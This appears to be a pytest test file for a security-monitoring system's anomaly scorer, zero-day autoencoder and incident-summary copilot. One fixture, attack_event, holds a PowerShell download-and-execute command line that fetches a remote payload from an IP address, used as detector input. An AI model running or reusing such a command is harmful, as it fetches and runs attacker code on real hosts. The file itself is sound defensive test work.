import pytest
import numpy as np
from app.ai_engines.anomaly_scorer import AnomalyScorer
from app.ai_engines.autoencoder import ZeroDayAutoencoder
from app.ai_engines.nlp_copilot import AiCopilot

def test_anomaly_scorer_benign_and_attack():
    scorer = AnomalyScorer()
    scorer.train_baseline()

    benign_event = {
        "severity_level": 1,
        "process_name": "svchost.exe",
        "command_line": "svchost -k netsvcs",
        "destination_port": 443,
        "event_type": "NETWORK_CONNECT"
    }
    if_score, xgb_score, features = scorer.score_event(benign_event)
    assert if_score < 0.6
    assert xgb_score < 0.5
    assert len(features) == 16

    attack_event = {
        "severity_level": 5,
        "process_name": "powershell.exe",
        "command_line": "powershell -Enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0... IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.4/payload.ps1')",
        "destination_port": 4444,
        "destination_ip": "185.220.101.4",
        "file_hash": "a9f83c1b2e8d4a7b0c9f8e7d6a5b4c3e2f1a0b9c",
        "mitre_technique": "T1059",
        "event_type": "PROCESS_SPAWN"
    }
    if_score_attack, xgb_score_attack, features_attack = scorer.score_event(attack_event)
    assert xgb_score_attack > 0.6

def test_autoencoder_zero_day_evaluation():
    ae = ZeroDayAutoencoder(threshold=0.08)
    ae.train_baseline()

    normal_vec = np.array([1.0, 2.0, 30.0, 2.5, 0.0, 443.0, 0.0, 0.0, 1.0, 0.0, 1.0, 1.0, 0.0, 0.0, 0.0, 1.0], dtype=np.float32)
    loss_normal, is_anom_normal = ae.evaluate_vector(normal_vec)
    assert isinstance(loss_normal, float)

    outlier_vec = np.array([5.0, 4.8, 999.0, 5.8, 1.0, 31337.0, 1.0, 1.0, 1.0, 1.0, 1.0, 1.0, 1.0, 1.0, 1.0, 25.0], dtype=np.float32)
    loss_outlier, is_anom_outlier = ae.evaluate_vector(outlier_vec)
    assert loss_outlier > loss_normal

def test_nlp_copilot_incident_summary():
    copilot = AiCopilot()
    summary = copilot.generate_incident_summary(
        incident_code="INC-8891",
        title="OS Credential Dumping detected on WIN-SRV-02",
        alerts=[{"mitre_technique_id": "T1003"}],
        ai_scores={"composite_score": 0.94, "risk_level": "CRITICAL", "is_zero_day_anomaly": True}
    )
    assert "INC-8891" in summary["narrative_summary"]
    assert summary["mitre_technique"] == "T1003"
    assert summary["recommended_action"] == "ISOLATE_HOST"
